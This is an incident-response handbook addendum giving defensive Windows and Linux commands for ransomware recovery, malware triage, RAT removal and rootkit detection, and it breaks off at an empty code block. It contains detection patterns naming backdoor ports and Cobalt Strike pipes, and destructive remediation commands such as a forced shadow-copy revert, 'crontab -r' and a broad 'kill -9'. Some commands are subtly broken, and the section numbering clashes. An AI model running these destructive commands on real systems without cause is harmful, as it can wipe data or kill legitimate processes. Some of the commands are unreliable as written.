## Sections 58–63

**Addendum to:** Remediation Handbook v1.0
**Status:** Complete
**Coverage:** Ransomware, Malware Triage, RATs, Rootkits, Fileless Malware, Cryptojacking

---

> **LEGAL NOTICE**
> This addendum is written for authorized security practitioners, system administrators, and incident responders handling systems they own or have explicit written permission to remediate. All commands are defensive. Use only on authorized systems.

---

## TABLE OF CONTENTS (This Addendum)

- 57. Ransomware Response and Recovery
- 58. Malware Triage and Removal (General)
- 59. Trojan and RAT Removal
- 60. Rootkit Detection and Removal
- 61. Fileless Malware and Memory-Resident Threats
- 62. Cryptojacking Detection and Removal

---

# PART — INCIDENT RESPONSE & MALWARE REMEDIATION

---

## 58. Ransomware Response and Recovery

### What it is
Ransomware is malware that encrypts victim files (or entire disk volumes) and demands payment for the decryption key. Modern ransomware is double-extortion: data is exfiltrated before encryption, so paying the ransom does not guarantee the data stays private. Families range from script-kiddie commodity tools (STOP/Djvu) to enterprise-targeting human-operated ransomware deployed by access brokers and ransomware-as-a-service groups (LockBit, BlackCat/ALPHV, Cl0p, Black Basta). Linux variants (Cheerscrypt, ESXiArgs, Royal) target hypervisors, NFS shares, and backup infrastructure specifically.

### Impact
Full loss of access to encrypted files. Ransom demands from $500 (commodity) to $10M+ (enterprise RaaS). Operational downtime. Regulatory breach notification obligations if PII encrypted or exfiltrated. Reputational damage. Backup destruction if the attacker had time to enumerate and wipe shadow copies, Veeam repos, and offsite targets.

### Detection

**Immediate indicators:**
```
# Windows — file extension changes and ransom note presence
dir /s /b C:\ | findstr /i ".locked .encrypted .crypt .WNCRY .ransom" 2>nul

# Check for ransom notes (common filenames)
dir /s /b C:\ | findstr /i "HOW_TO_DECRYPT README_FOR_DECRYPT RECOVER_FILES" 2>nul

# Volume Shadow Copy status (first thing to check)
vssadmin list shadows
vssadmin list shadowstorage

# Check VSS service state
sc query VSS
wmic shadowcopy list brief
```

```bash
# Linux — find recently modified files with unusual extensions
find / -newer /tmp/marker -name "*.locked" -o -name "*.encrypted" -o -name "*.crypt" 2>/dev/null

# Create a time marker first if needed
touch -t $(date -d '2 hours ago' +%Y%m%d%H%M) /tmp/marker

# Check for ransom notes
find / -name "HOW_TO_DECRYPT*" -o -name "README_DECRYPT*" -o -name "RESTORE_FILES*" 2>/dev/null

# Check for unusual encryption processes
ps aux | grep -iE "openssl|encrypt|crypt" | grep -v grep
lsof | grep deleted  # files held open by ransomware process
```

**Identify the ransomware family:**
1. Upload a sample encrypted file + ransom note to **https://id-ransomware.malwarehunterteam.com/**
2. Upload to **https://www.nomoreransom.org/crypto-sheriff.php** — checks for available decryptors
3. Submit sample hash to VirusTotal: `Get-FileHash -Algorithm SHA256 <suspiciousfile> | Select Hash`
4. MalwareBytes AdwCleaner can identify family from active system artifacts

**Check for available decryptors:**
- https://www.nomoreransom.org/en/decryption-tools.html — maintained by Europol/INTERPOL
- https://www.avast.com/ransomware-decryption-tools
- https://www.emsisoft.com/ransomware-decryption-tools/
- Emsisoft has free decryptors for: STOP/Djvu, BlackMatter, Conti, Maze, REvil (some keys)

### Remediation

**Phase 1 — Isolation (execute in this order, do not skip steps)**

```
# Windows — immediate network isolation
# 1. Disable network adapters (fastest)
Get-NetAdapter | Disable-NetAdapter -Confirm:$false

# 2. If remote: block at firewall first, then isolate
netsh advfirewall set allprofiles firewallpolicy blockinbound,blockoutbound

# 3. Disable WiFi
netsh interface set interface "Wi-Fi" admin=disabled

# 4. Isolate at switch level (call network team)
# Port shutdown: interface GigabitEthernet0/1 → shutdown

# 5. Disable SMB to prevent lateral spread
Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force
Set-SmbServerConfiguration -EnableSMB2Protocol $false -Force
```

```bash
# Linux — immediate network isolation
# Kill all outbound connections
iptables -I OUTPUT -j DROP
iptables -I INPUT -j DROP
# Allow only SSH from your admin IP for remote work
iptables -I INPUT -s <YOUR_ADMIN_IP> -p tcp --dport 22 -j ACCEPT
iptables -I OUTPUT -d <YOUR_ADMIN_IP> -p tcp --sport 22 -j ACCEPT

# Or disable the NIC entirely
ip link set eth0 down
```

**Phase 2 — Evidence Preservation (before any remediation)**

```
# Windows — capture volatile state
ipconfig /all > C:\ir\network_state.txt
netstat -ano > C:\ir\connections.txt
tasklist /v > C:\ir\processes.txt
Get-ScheduledTask | Export-Csv C:\ir\scheduled_tasks.csv
reg export HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run C:\ir\run_keys.reg

# Capture event logs (Security, System, Application)
wevtutil epl Security C:\ir\Security.evtx
wevtutil epl System C:\ir\System.evtx
wevtutil epl Application C:\ir\Application.evtx

# Linux — capture volatile state
netstat -tulnp > /ir/connections.txt
ps auxf > /ir/processes.txt
ss -tulnp > /ir/sockets.txt
last > /ir/logins.txt
crontab -l > /ir/crontab.txt
cat /etc/crontab >> /ir/crontab.txt
ls /etc/cron.* >> /ir/crontab.txt
```

**Phase 3 — Safe Mode Boot (Windows)**

```
# Boot into Safe Mode with Networking for analysis
# (do this BEFORE running any removal tools)
bcdedit /set {current} safeboot minimal
shutdown /r /t 0

# After booting safe mode — run removal tools
# Return to normal boot after remediation:
bcdedit /deletevalue {current} safeboot
shutdown /r /t 0
```

**Phase 4 — Shadow Copy Recovery (if not wiped)**

```
# Check what's available
vssadmin list shadows /for=C:

# Restore specific file from shadow copy
# (replace {GUID} with actual shadow copy ID from list shadows output)
mklink /d C:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
copy C:\shadowcopy\Users\username\Documents\important.docx C:\recovered\

# Or use Previous Versions GUI: right-click folder → Properties → Previous Versions

# Restore entire volume from VSS (destructive — wipes current state)
vssadmin revert shadow /shadow={GUID} /forcerevert
```

**Phase 5 — Backup Restoration**

```
# Windows Server Backup restore
wbadmin get versions -backupTarget:<backup_location>
wbadmin start recovery -version:<version_identifier> -itemType:Volume -items:C: -recoveryTarget:C:

# Linux — rsync from clean backup
rsync -avz --delete backup-server:/backups/prod/ /restored/

# Verify backup integrity before restoring
sha256sum -c /backups/checksums.sha256

# Test restore to isolated environment first — never restore directly to production
# before confirming backup is clean and not infected
```

**Phase 6 — Rebuild from Known-Good State**

When decryptors are unavailable and backups are compromised:

1. Provision new infrastructure (new VMs, new OS install from verified ISO)
2. Restore data only (not executables) from the most recent clean backup
3. Verify backup predates the infection window (check logs for earliest encrypted file)
4. Re-install all applications from vendor sources — never restore binaries from a compromised backup
5. Change all credentials before reconnecting to network (domain admin, service accounts, API keys)
6. Patch the initial access vector before going live

**Linux ransomware removal:**
```bash
# ESXiArgs / hypervisor ransomware — check encrypt script artifacts
find / -name "encrypt" -o -name "*.args" 2>/dev/null
# CISA published ESXiArgs recovery script:
# https://github.com/cisagov/ESXiArgs-Recover

# Stop encryption process if still running
kill -9 $(lsof | grep "\.py\|encrypt\|crypt" | awk '{print $2}' | sort -u)

# Remove persistence
crontab -r                          # remove attacker crontab
rm -f /etc/cron.d/attacker_job     # check cron.d
systemctl disable <suspicious.service>
rm -f /etc/systemd/system/<suspicious.service>
systemctl daemon-reload
```

### The 3-2-1-1-0 Backup Rule

| Digit | Meaning |
|-------|---------|
| **3** | Three copies of data (production + 2 backups) |
| **2** | Two different storage media types (e.g., SSD + tape or cloud) |
| **1** | One copy offsite (geographically separate, different provider) |
| **1** | One copy offline / air-gapped (physically disconnected, ransomware cannot reach it) |
| **0** | Zero errors on last verified restore test (backups that aren't tested aren't backups) |

The final **0** is the critical addition over the older 3-2-1 rule. Ransomware operators specifically hunt for and destroy connected backup infrastructure (Veeam repos, NAS shares, cloud sync targets). An air-gapped backup that has never been test-restored is not a backup — it's a hope.

**Backup verification cadence:**
```bash
# Weekly: verify backup job completed and check log for errors
# Monthly: restore a random sample of files and confirm integrity
# Quarterly: full restore drill to isolated environment — time the process
# After any infrastructure change: force an immediate backup + verify
```

### Verification

```
# Confirm ransomware process no longer running
Get-Process | Where-Object {$_.CPU -gt 50} | Sort CPU -Descending

# Confirm VSS is healthy and shadow copies exist
vssadmin list shadows

# Confirm no new encryption activity (watch for file modification bursts)
Get-WinEvent -LogName Security -FilterXPath "*[System[EventID=4663]]" |
  Select -First 20 | Format-List TimeCreated, Message

# Linux — watch for encryption activity
inotifywait -m -r /home /var /etc -e modify,create 2>/dev/null |
  grep -v "\.log\|journal\|tmp"

# Verify restored files match known checksums
sha256sum -c checksums.sha256
```

### Tools

- **ID Ransomware** — https://id-ransomware.malwarehunterteam.com/ (family identification)
- **No More Ransom** — https://www.nomoreransom.org/ (free decryptors, Europol-backed)
- **Emsisoft Decryptor Tools** — https://www.emsisoft.com/ransomware-decryption-tools/
- **MalwareBytes** — initial triage and commodity ransomware removal
- **Sysinternals Autoruns** — persistence cleanup after ransomware removal
- **vssadmin** — Windows built-in, shadow copy management
- **Veeam / Windows Server Backup** — enterprise backup restoration
- **CISA Ransomware Guide** — https://www.cisa.gov/stopransomware/ransomware-guide

---

## 59. Malware Triage and Removal (General)

### What it is
General-purpose malware encompasses any malicious software deployed to achieve unauthorized objectives: data theft, persistence, lateral movement staging, botnet enrollment, or serving as a delivery mechanism for secondary payloads. Unlike ransomware (which announces itself), most malware operates silently. Triage is the process of establishing what is running, what has persistence, and what has communicated outbound — before deciding on removal strategy. Rushing removal without triage destroys forensic evidence and misses related components.

### Impact
Varies by payload: credential harvesting, sensitive data exfiltration, use as botnet node (DDoS, spam relay, cryptomining), lateral movement platform, or persistent access for future operations. The initial malware infection is often a dropper — the real damage comes from secondary payloads and dwell time.

### Detection

**Windows — Process Analysis (Sysinternals Process Explorer)**

```
# Download Sysinternals Suite
# https://learn.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite
# Or install via winget:
winget install Microsoft.Sysinternals.ProcessExplorer

# Process Explorer — what to look for:
# - Processes with no icon (unpackaged)
# - Purple-highlighted processes (packed/compressed executables)
# - Processes masquerading as system processes (svchost.exe NOT under services.exe)
# - Processes with no description or company name
# - Processes running from temp dirs: %TEMP%, %APPDATA%, C:\Users\Public\

# Command-line process listing with full paths
wmic process get processid,parentprocessid,executablepath,commandline /format:csv > C:\ir\processes.csv

# PowerShell — find processes running from suspicious paths
Get-Process | Select-Object Name, Id, Path |
  Where-Object {$_.Path -match "Temp|AppData|Public|Downloads"} |
  Format-Table -AutoSize

# Check process parent-child relationships
# Suspicious: cmd.exe spawned by winword.exe, powershell.exe spawned by excel.exe
Get-WmiObject Win32_Process | Select ProcessId, ParentProcessId, Name, CommandLine |
  Sort ParentProcessId | Export-Csv C:\ir\process_tree.csv
```

**Windows — Autoruns (Persistence Enumeration)**

```
# Sysinternals Autoruns — shows EVERYTHING that runs at startup
# Run as Administrator, enable: Options → Scan Options → Check VirusTotal.com
autorunsc.exe -a * -c -h -s > C:\ir\autoruns.csv

# Command-line equivalent — check all persistence locations:

# Registry Run keys
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce

# Scheduled Tasks
schtasks /query /fo LIST /v > C:\ir\scheduled_tasks.txt
# Look for tasks with actions pointing to temp dirs or encoded commands

# Services
sc query type= all state= all > C:\ir\services.txt
Get-Service | Where-Object {$_.StartType -eq 'Automatic'} |
  Select Name, DisplayName, Status | Export-Csv C:\ir\services.csv

# Startup folders
dir "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup"
dir "%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup"

# Browser extensions (common persistence)
dir "%LOCALAPPDATA%\Google\Chrome\User Data\Default\Extensions"
dir "%APPDATA%\Mozilla\Firefox\Profiles"
```

**Windows — Network Connection Audit**

```
# netstat with PIDs
netstat -ano | findstr ESTABLISHED
netstat -ano | findstr LISTENING

# Map PID to process
# Get-Process -Id <PID> | Select Path

# TCPView (Sysinternals) — live GUI version of netstat
# https://learn.microsoft.com/en-us/sysinternals/downloads/tcpview

# PowerShell — connections with process names
Get-NetTCPConnection -State Established |
  Select LocalAddress, LocalPort, RemoteAddress, RemotePort,
    @{Name='Process';Expression={(Get-Process -Id $_.OwningProcess -EA SilentlyContinue).Name}} |
  Sort RemoteAddress | Format-Table -AutoSize

# DNS cache — see what domains the machine has resolved recently
ipconfig /displaydns | findstr "Record Name" | sort | uniq

# Check hosts file for malicious redirects
notepad C:\Windows\System32\drivers\etc\hosts
```

**Linux — Malware Triage**

```bash
# Process analysis
ps auxf                                      # full process tree
ls -la /proc/*/exe 2>/dev/null | grep deleted  # processes with deleted executables
                                                # (fileless malware indicator)

# Find processes with no corresponding binary
for pid in /proc/[0-9]*/; do
  pid_num=$(basename $pid)
  exe=$(readlink $pid/exe 2>/dev/null)
  if [ -z "$exe" ] || [[ "$exe" == *"(deleted)"* ]]; then
    echo "PID $pid_num: $exe"
    cat $pid/cmdline 2>/dev/null | tr '\0' ' '
    echo
  fi
done

# Network connections with PIDs
ss -tulnp
netstat -tulnp  # if ss unavailable
lsof -i         # all internet connections by process

# Find recently modified system binaries (attacker may have replaced them)
find /usr/bin /usr/sbin /bin /sbin -newer /tmp/marker -type f 2>/dev/null

# Check LD_PRELOAD rootkit (userland library injection)
cat /etc/ld.so.preload          # should be empty; any entry is suspicious
env | grep LD_PRELOAD           # should be empty

# Check for hidden files/directories
ls -la / | grep "^\."
find / -name ".*" -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null |
  grep -v "\.config\|\.cache\|\.local\|\.bash"

# Cron persistence
crontab -l -u root
for user in $(cut -f1 -d: /etc/passwd); do crontab -l -u $user 2>/dev/null; done
ls -la /etc/cron*
cat /etc/cron.d/*
```

**Linux — chkrootkit**

```bash
# Install
apt install chkrootkit          # Debian/Ubuntu
yum install chkrootkit          # RHEL/CentOS

# Run
chkrootkit                      # scan all tests
chkrootkit -q                   # quiet mode — only show infections
chkrootkit lrk                  # test for Linux Rootkit 5/6
chkrootkit sniffer              # check for promiscuous interfaces

# WARNING: chkrootkit uses the OS binaries — on a compromised system,
# those binaries may lie. Boot from external media for definitive results.
```

**Linux — rkhunter**

```bash
apt install rkhunter
rkhunter --update               # update database
rkhunter --propupd              # update file property database (run on clean system first)
rkhunter --check --sk           # skip key press, full scan
rkhunter --check --rwo          # report warnings only

# Key checks rkhunter performs:
# - SHA256 hashes of system binaries vs known-good
# - /dev directory for unusual files
# - Network ports and interfaces
# - Startup files and cron
# - Hidden files and directories
```

**File Quarantine vs Deletion**

```
# Windows — quarantine to isolated directory (preferred over immediate deletion)
# Preserve evidence before removing

New-Item -ItemType Directory -Path C:\quarantine -Force
Move-Item "C:\Users\victim\AppData\Roaming\malware.exe" C:\quarantine\
# Set ACL to deny all access
icacls C:\quarantine /inheritance:r /deny "Everyone:(F)"

# Calculate hash for IOC reporting before quarantine
Get-FileHash C:\quarantine\malware.exe -Algorithm SHA256

# Submit to VirusTotal for analysis
# https://www.virustotal.com/gui/home/upload
# Or use vt-cli: winget install VirusTotal.vt-cli
vt scan file C:\quarantine\malware.exe
```

```bash
# Linux — quarantine
mkdir -p /quarantine
chmod 700 /quarantine
cp /path/to/malware /quarantine/
sha256sum /path/to/malware > /quarantine/malware.sha256
# Immobilize without deleting
chattr +i /quarantine/malware     # make immutable

# Verify before deleting the original
rm /path/to/malware               # only after quarantine copy confirmed
```

**Common Windows Persistence Locations**

| Location | Path |
|----------|------|
| Registry Run (user) | `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` |
| Registry Run (system) | `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` |
| Registry RunOnce | Same paths with `RunOnce` |
| Startup folder (user) | `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` |
| Startup folder (all users) | `%ProgramData%\Microsoft\Windows\Start Menu\Programs\Startup` |
| Scheduled Tasks | `C:\Windows\System32\Tasks\` |
| Services | `HKLM\SYSTEM\CurrentControlSet\Services\` |
| DLL hijacking | Application directories, `C:\Windows\System32\` |
| WMI subscriptions | `root\subscription` namespace |
| Boot execute | `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\BootExecute` |
| AppInit_DLLs | `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs` |

**Common Linux Persistence Locations**

| Location | Path |
|----------|------|
| User crontab | `/var/spool/cron/crontabs/<user>` |
| System cron | `/etc/cron.d/`, `/etc/crontab` |
| Systemd units | `/etc/systemd/system/`, `/lib/systemd/system/` |
| Init scripts | `/etc/init.d/`, `/etc/rc.local` |
| SSH authorized keys | `~/.ssh/authorized_keys` |
| Profile scripts | `~/.bashrc`, `~/.bash_profile`, `/etc/profile.d/` |
| LD_PRELOAD | `/etc/ld.so.preload` |
| Dynamic linker | `/etc/ld.so.conf.d/` |
| PAM modules | `/etc/pam.d/` |
| Sudo rules | `/etc/sudoers`, `/etc/sudoers.d/` |

### Remediation

```
# Windows — remove malware and clean persistence
# Step 1: Kill the process
Stop-Process -Id <PID> -Force

# Step 2: Remove registry persistence
Remove-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "MalwareName"

# Step 3: Remove scheduled task
Unregister-ScheduledTask -TaskName "MaliciousTask" -Confirm:$false

# Step 4: Remove service
sc stop MaliciousService
sc delete MaliciousService

# Step 5: Remove the binary
Remove-Item "C:\path\to\malware.exe" -Force

# Step 6: Clear DNS cache
ipconfig /flushdns

# Step 7: Check and restore hosts file if modified
notepad C:\Windows\System32\drivers\etc\hosts
```

```bash
# Linux — remove malware and clean persistence
# Kill process
kill -9 <PID>

# Remove cron persistence
crontab -r -u <user>            # removes entire crontab — verify first
crontab -e -u <user>            # edit to remove specific entries

# Disable and remove systemd service
systemctl stop malicious.service
systemctl disable malicious.service
rm /etc/systemd/system/malicious.service
systemctl daemon-reload

# Remove SSH backdoor key
# Edit ~/.ssh/authorized_keys and remove attacker's public key

# Restore modified system binaries from package manager
apt --reinstall install <package>
rpm -Uvh --force <package>       # RHEL/CentOS

# Clear LD_PRELOAD
> /etc/ld.so.preload             # empty the file
ldconfig                         # rebuild linker cache
```

### Verification

```
# Windows — confirm clean state
autorunsc.exe -a * -c -h -s | findstr /i "virus\|malware\|suspicious"
Get-NetTCPConnection -State Established | Where {$_.RemotePort -notin 80,443,53}
Get-Process | Select Name,Id,Path | Where {$_.Path -match "Temp|AppData"}

# Linux
rkhunter --check --rwo            # should return no warnings
chkrootkit -q                     # should return no infections
ss -tulnp                         # review all listening services
find /etc/cron* /var/spool/cron -type f -newer /tmp/incident_start
```

### Tools

- **Sysinternals Process Explorer** — https://learn.microsoft.com/en-us/sysinternals/downloads/process-explorer
- **Sysinternals Autoruns** — https://learn.microsoft.com/en-us/sysinternals/downloads/autoruns
- **Sysinternals TCPView** — https://learn.microsoft.com/en-us/sysinternals/downloads/tcpview
- **chkrootkit** — http://www.chkrootkit.org/
- **rkhunter** — http://rkhunter.sourceforge.net/
- **MalwareBytes** — https://www.malwarebytes.com/
- **VirusTotal** — https://www.virustotal.com/
- **Any.run** — interactive malware sandbox — https://app.any.run/

---

## 60. Trojan and RAT Removal

### What it is
A Remote Access Trojan (RAT) is malware that opens a persistent covert channel from the victim's machine to an attacker-controlled C2 (command and control) server. Unlike a firewall-piercing reverse shell, modern RATs implement full featured remote administration: keylogging, screenshot capture, webcam/microphone access, file manager, credential extraction, lateral movement pivoting, and arbitrary code execution. They masquerade as legitimate software and use encrypted C2 communications over common ports (80, 443, 8080) to evade detection. Delivery is typically via phishing email, trojanized software downloads, or drive-by download. Common families: AsyncRAT, njRAT, Remcos, QuasarRAT, DarkComet. Cobalt Strike Beacon is the post-exploitation agent of choice for advanced threat actors.

### Impact
Complete loss of host confidentiality. Keystroke logging captures credentials including those typed after infection. Webcam and microphone access enables covert surveillance. Attacker pivot point for lateral movement across the network. Credential harvesting from browser stores, Outlook profiles, and credential managers. File exfiltration of all accessible data. The machine becomes an attacker-controlled node inside the network perimeter.

### Detection

**Unusual outbound connections — primary indicator**

```
# Windows — find established connections to uncommon destinations
netstat -ano | findstr ESTABLISHED

# Map PID to process and check for unexpected foreign hosts
Get-NetTCPConnection -State Established |
  Select LocalAddress, LocalPort, RemoteAddress, RemotePort,
    @{Name='Process';Expression={(Get-Process -Id $_.OwningProcess -EA 0).Name}},
    @{Name='Path';Expression={(Get-Process -Id $_.OwningProcess -EA 0).MainModule.FileName}} |
  Where-Object {$_.RemotePort -notin 80,443,53,8080} |
  Format-Table -AutoSize

# Check for RAT-typical port usage
netstat -ano | findstr ":1604\|:6666\|:4444\|:5555\|:7777\|:8888\|:9999\|:1080"

# DNS queries to RAT C2 domains (check DNS cache)
ipconfig /displaydns | Select-String "Record Name|A \(Host\)" | Out-File C:\ir\dns_cache.txt
```

```bash
# Linux
ss -tulnp | grep ESTABLISHED
lsof -i -n | grep ESTABLISHED      # all connections with process info
# Look for outbound connections from unexpected processes (nginx, sshd connecting OUT is suspicious)
```

**Keylogger and surveillance indicators:**

```
# Windows — check for keyboard hook registration (requires Sysinternals)
# Process Explorer → Right-click process → Properties → Performance → check for Hook activity

# PowerShell — find processes with raw input capture
Get-WmiObject Win32_Process | Where-Object {
  $_.CommandLine -match "GetAsyncKeyState|SetWindowsHookEx|RawInput"
} | Select Name, ProcessId, CommandLine

# Check for screen capture artifacts
dir "%TEMP%\*.png" "%TEMP%\*.jpg" "%APPDATA%\*.png" /s /b 2>nul

# Webcam access — check recent camera usage in Windows privacy settings
Get-ItemProperty "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\webcam\NonPackaged\*" |
  Select PSChildName, LastUsedTimeStart | Sort LastUsedTimeStart -Descending
```

**Common RAT process/file indicators:**

```
# AsyncRAT artifacts
dir "%APPDATA%\Roaming\AsyncClient" /s /b 2>nul
reg query HKCU\SOFTWARE\AsyncRAT 2>nul

# njRAT artifacts
dir "%TEMP%\*Server*" "%APPDATA%\*Server*" /b /s 2>nul
netstat -ano | findstr ":1177\|:5552"  # njRAT default ports

# Remcos artifacts
reg query "HKCU\SOFTWARE\Remcos*" 2>nul
dir "%APPDATA%\Remcos" /b /s 2>nul

# Cobalt Strike Beacon indicators
# Named pipes (common CS communication method)
# Sysinternals Handle: handle.exe -a | findstr "\\pipe\\"
# Typical named pipes: \msagent_*, \postex_*, \status_*, \mojo*

# Generic — high-entropy process names (random character strings indicate packed/obfuscated)
Get-Process | Where-Object {$_.Name -match "^[a-z0-9]{8,}$"} |
  Select Name, Id, Path
```

**Lateral movement artifacts:**

```
# Windows — check for suspicious remote logons
Get-WinEvent -LogName Security -FilterXPath "*[System[EventID=4624]]" |
  Where-Object {$_.Message -match "Type 3|Type 10"} |
  Select TimeCreated, Message | Select -First 20

# Failed logon attempts from internal IPs
Get-WinEvent -LogName Security -FilterXPath "*[System[EventID=4625]]" |
  Select -First 30 | Format-List TimeCreated, Message

# Net session / SMB connections
net session                         # active SMB sessions from other machines
net use                             # mapped drives (attacker may have mapped shares)

# PsExec artifacts (common RAT lateral movement tool)
reg query HKLM\SYSTEM\CurrentControlSet\Services\PSEXESVC
Get-WinEvent -LogName System | Where-Object {$_.Message -match "PSEXESVC"} | Select -First 10
```

### Remediation

**Step 1 — Kill the RAT process**

```
# Identify PID from connection analysis above
Stop-Process -Id <RAT_PID> -Force

# If process respawns, find and kill the parent
(Get-WmiObject Win32_Process -Filter "ProcessId = <RAT_PID>").ParentProcessId
Stop-Process -Id <PARENT_PID> -Force
```

**Step 2 — Remove persistence**

```
# Remove registry run keys
Remove-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "<RATName>"
Remove-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "<RATName>"

# Remove scheduled task
Unregister-ScheduledTask -TaskName "<RATTask>" -Confirm:$false

# Remove service (if RAT installed as service)
sc stop <RATServiceName>
sc delete <RATServiceName>

# Remove startup folder entry
Remove-Item "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\<rat.lnk>"

# Check and clean WMI persistence (advanced RATs use this)
Get-WMIObject -Namespace root\subscription -Class __EventFilter |
  Where-Object {$_.Name -notlike "SCM*"} | Remove-WMIObject
Get-WMIObject -Namespace root\subscription -Class CommandLineEventConsumer |
  Remove-WMIObject
Get-WMIObject -Namespace root\subscription -Class __FilterToConsumerBinding |
  Remove-WMIObject
```

**Step 3 — Block C2 communication**

```
# Add firewall rule to block the C2 IP while you clean
netsh advfirewall firewall add rule name="Block RAT C2" dir=out
  remoteip=<C2_IP_ADDRESS> action=block

# Block the C2 domain in hosts file
echo "0.0.0.0 malicious-c2-domain.com" >> C:\Windows\System32\drivers\etc\hosts

# Flush DNS cache
ipconfig /flushdns
```

**Step 4 — Credential Reset Requirements**

After any confirmed RAT infection, all credentials accessible from the compromised machine must be treated as stolen. This is not optional.

```
# Priority credential reset order:
# 1. Domain Administrator and privileged accounts (immediate)
# 2. Local Administrator accounts on compromised host
# 3. Service accounts with access to the machine
# 4. Any credentials typed or used during infection window
# 5. Browser-saved passwords (export and review, then delete browser profile)
# 6. SSH keys (revoke and reissue)
# 7. API keys with access from the machine
# 8. Email account on the machine
# 9. VPN credentials
# 10. All other accounts logged into during infection window

# Windows — force domain password reset
# (run on domain controller)
Set-ADAccountPassword -Identity <username> -Reset -NewPassword (ConvertTo-SecureString -AsPlainText "<NewPassword>" -Force)
Set-ADUser -Identity <username> -ChangePasswordAtLogon $true

# Clear browser credentials (Chrome)
Remove-Item "%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data" -Force
Remove-Item "%LOCALAPPDATA%\Google\Chrome\User Data\Default\Cookies" -Force

# Revoke all active sessions if using Azure AD / Entra ID
Revoke-AzureADUserAllRefreshToken -ObjectId <user_object_id>
```

**Step 5 — Check for lateral movement**

```
# Review all systems the compromised account had access to
# Check logon events on other hosts for the compromised account
# Windows event ID 4624 (logon) and 4648 (explicit credential logon)
# across all systems in the domain:

Invoke-Command -ComputerName (Get-ADComputer -Filter *).Name -ScriptBlock {
  Get-WinEvent -LogName Security -FilterXPath
    "*[System[EventID=4624] and EventData[Data[@Name='TargetUserName']='<compromised_user>']]" |
  Select TimeCreated, MachineName | Select -First 5
} -ErrorAction SilentlyContinue
```

### Verification

```
# Confirm C2 connection no longer active
netstat -ano | findstr <C2_IP>      # should return nothing
Get-NetTCPConnection -State Established | Where {$_.RemoteAddress -eq "<C2_IP>"}

# Confirm persistence removed
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
schtasks /query /fo LIST | findstr "<RATTask>"     # should return nothing

# Confirm RAT binary gone
Test-Path "C:\path\to\rat.exe"     # should return False

# Run Autoruns — verify no unknown entries
autorunsc.exe -a * -c -h -s -vt 2>nul | findstr /i "unknown\|no match"
```

### Tools

- **Sysinternals Process Explorer** — parent/child tree, network connections per process
- **Sysinternals TCPView** — live connection monitoring
- **Sysinternals Autoruns** — full persistence enumeration
- **Wireshark** — capture and analyze C2 traffic patterns
- **Netstat / ss** — built-in connection listing
- **MalwareBytes** — automated RAT detection and removal
- **Loki IOC Scanner** — https://github.com/Neo23x0/Loki (signature-based, scans for known RAT artifacts)
- **CAPE Sandbox** — https://github.com/kevoreilly/CAPEv2 (analyze RAT behavior safely)

---

## 61. Rootkit Detection and Removal

### What it is
A rootkit is malware that modifies the operating system itself to hide its presence. The name comes from the attacker obtaining root (administrator) access, then installing a kit to maintain it invisibly. Userland rootkits operate in user space by hooking API calls and library functions (LD_PRELOAD on Linux, IAT/SSDT hooks on Windows) — they intercept `ls`, `ps`, `netstat` outputs and filter out attacker-controlled processes and files. Kernel rootkits load as kernel modules or drivers, operating below the OS — they modify kernel data structures directly, making detection from within the running OS unreliable. Bootkits (MBR/VBR rootkits) infect the bootloader, executing before the OS and persisting across reinstalls unless the MBR is explicitly wiped.

### Impact
Persistent, hidden access that survives reboots and evades standard detection. The attacker has root/SYSTEM privileges. Any output from OS utilities (`ps`, `netstat`, `ls`, `dir`, Task Manager) may be filtered and cannot be trusted. Credential harvesting at the kernel level is possible. Defenders cannot trust the compromised OS to report accurately on its own state — this is the defining characteristic of a rootkit infection.

### Detection

**Linux — chkrootkit**

```bash
apt install chkrootkit
chkrootkit                        # full test suite
chkrootkit -q                     # quiet — warnings and infections only
chkrootkit -r /mnt/suspect        # check mounted external filesystem (safer)

# Key test modules:
# aliens — check for suspicious files in /dev
# bindshell — check for backdoor bind shells
# lkm — check for suspicious kernel modules
# promisc — check for interfaces in promiscuous mode
# sniffer — check for packet sniffers
# rootdir — check for rootdir replacement

# Check kernel modules manually
lsmod                             # list loaded modules
cat /proc/modules                 # direct kernel source
# Compare — if lsmod hides a module that /proc/modules shows, rootkit confirmed
modinfo <suspicious_module>
```

**Linux — rkhunter**

```bash
apt install rkhunter
rkhunter --update
rkhunter --propupd               # IMPORTANT: run this on a clean system to establish baseline
                                  # Running propupd after infection updates baseline to infected state
rkhunter --check --sk --rwo      # scan, skip key, report warnings only

# What rkhunter checks:
# Binary hashes against known-good database
# /dev directory (rootkits often hide files here)
# Suspicious strings in processes and kernel symbols
# Hidden files and dirs
# Network backdoors
# Local host-based checks

# Manual /proc comparison — detect hidden processes
ls /proc | grep -E '^[0-9]+$' | sort -n > /tmp/proc_pids.txt
ps aux | awk 'NR>1 {print $2}' | sort -n > /tmp/ps_pids.txt
# Processes in /proc but not in ps = hidden by rootkit
comm -23 /tmp/proc_pids.txt /tmp/ps_pids.txt
```

**Linux — LD_PRELOAD rootkit detection**

```bash
